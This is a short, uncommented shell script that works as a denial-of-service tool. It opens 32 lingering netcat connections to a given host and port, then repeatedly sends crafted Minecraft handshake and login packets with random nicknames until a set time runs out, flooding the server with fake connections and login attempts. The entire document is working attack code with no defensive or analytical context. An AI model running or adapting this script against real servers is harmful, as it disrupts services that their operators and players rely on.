#!/bin/sh
T=$1
P=$2
D=$3
END=$(($(date +%s)+D))
i=0
while [ $i -lt 32 ]; do
  if [ "$P" = "22" ]; then
    (sleep "$D") | nc "$T" "$P" >/dev/null 2>&1 &
  else
    (printf '\020'; sleep "$D") | nc "$T" "$P" >/dev/null 2>&1 &
  fi
  i=$((i+1))
done
HLEN=${#T}
BL=$((HLEN+7))
HB=$((P/256))
LB=$((P%256))
O() { printf "%03o" "$1"; }
while [ "$(date +%s)" -lt "$END" ]; do
  NICK="p$(date +%s)$$RANDOM"
  NL=${#NICK}
  LL=$((NL+2))
  {
    printf "\\$(O $BL)\\000\\362\\005\\$(O $HLEN)$T\\$(O $HB)\\$(O $LB)\\002"
    printf "\\$(O $LL)\\000\\$(O $NL)$NICK"
    sleep 1
  } | nc "$T" "$P" >/dev/null 2>&1
done
for P in $(jobs -p); do kill "$P" 2>/dev/null; done
